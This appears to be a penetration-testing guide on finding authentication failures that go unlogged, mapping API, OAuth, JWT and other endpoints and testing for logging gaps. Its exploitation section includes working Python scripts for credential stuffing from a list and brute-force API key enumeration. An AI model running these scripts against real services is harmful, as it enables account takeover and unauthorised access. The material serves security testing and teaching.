# Exploiting Unlogged Authentication Failures

## Overview

Many apps fail to log certain auth failure types, creating monitoring blind spots allowing brute force, credential stuffing, and API key enumeration without alerts or lockouts. Identifying unlogged endpoints is itself an OWASP A09:2021 finding.

## Common Unlogged Auth Surfaces

| Endpoint Type | Typically Logged | Often Unlogged |
|--------------|-----------------|----------------|
| Web login form (`/login`) | Yes | — |
| REST API auth (`/api/auth`) | Sometimes | API key validation |
| GraphQL auth mutation | Rarely | Query-level auth checks |
| OAuth token endpoint | Sometimes | Client credential validation |
| WebSocket auth | Rarely | Token validation on upgrade |
| Mobile API endpoints | Sometimes | Certificate pinning bypass |
| SSO/SAML assertion | Sometimes | Assertion replay |
| JWT validation (stateless) | Rarely | Invalid/expired token rejections |

### API Key Validation Without Logging

```python
# Common pattern — middleware silently rejects
def api_key_middleware(request):
    key = request.headers.get('X-API-Key')
    if key not in valid_keys:
        return Response(status=401)  # No logging
    request.user = key_to_user[key]
    return next(request)
```

### OAuth Gaps

```
# Logged: POST /oauth/token (issuance)
# NOT logged: GET /api/resource with invalid Bearer token
# NOT logged: POST /oauth/token with invalid client_secret
# NOT logged: POST /oauth/token with invalid refresh_token
```

### Stateless JWT

JWT validated in middleware — failures return 401 with no log entry. Signature brute force or stolen token testing goes undetected.

## Testing Methodology

### Step 1: Map auth endpoints

- Web login forms
- API auth endpoints
- OAuth token endpoints
- WebSocket upgrade endpoints
- GraphQL auth mutations
- Password reset verification

### Step 2: Test with known-bad credentials

```bash
curl -si "https://target.example.com/login" \
  -d "username=LOGGING_TEST_USER_12345&password=LOGGING_TEST_PASS"

curl -si "https://target.example.com/api/users" \
  -H "X-API-Key: LOGGING_TEST_KEY_12345"

curl -si "https://target.example.com/api/users" \
  -H "Authorization: Bearer LOGGING_TEST_TOKEN_12345"

curl -si "https://target.example.com/oauth/token" \
  -d "grant_type=client_credentials&client_id=LOGGING_TEST&client_secret=LOGGING_TEST"
```

### Step 3: Verify log generation

Search accessible logs (admin panel, Kibana, audit API) for test credential strings. Absence confirms logging gap.

### Step 4: Assess impact

- Brute force feasibility without alerts
- Rate limiting present without logging (silent lockout — still gap)
- Account lockout depending on log-based counting (missing logs = no lockout)

## Exploitation Scenarios

### Undetected Credential Stuffing

```python
import requests

with open('credential_list.txt') as f:
    for line in f:
        email, password = line.strip().split(':')
        resp = requests.post('https://target.example.com/api/auth',
                           json={'email': email, 'password': password})
        if resp.status_code == 200:
            print(f'Valid: {email}:{password}')
```

### API Key Enumeration

```python
import requests, string, itertools

base_url = 'https://target.example.com/api/data'
for key in itertools.product(string.ascii_lowercase + string.digits, repeat=6):
    key_str = ''.join(key)
    resp = requests.get(base_url, headers={'X-API-Key': key_str})
    if resp.status_code != 401:
        print(f'Valid key: {key_str}')
```

## Key Takeaways

- API auth endpoints most commonly unlogged — web login well-monitored, API auth overlooked
- Stateless JWT validation lacks logging — no session management system to record failures
- Unlogged auth failures undermine both detection (SIEM alerts) and prevention (lockout depends on failure counting)
- Testing requires log access to confirm absence — if unavailable, report risk based on behavior (no rate limiting, no CAPTCHA, no lockout)
- OAuth `client_secret` and API key validation = high-value targets for undetected brute force
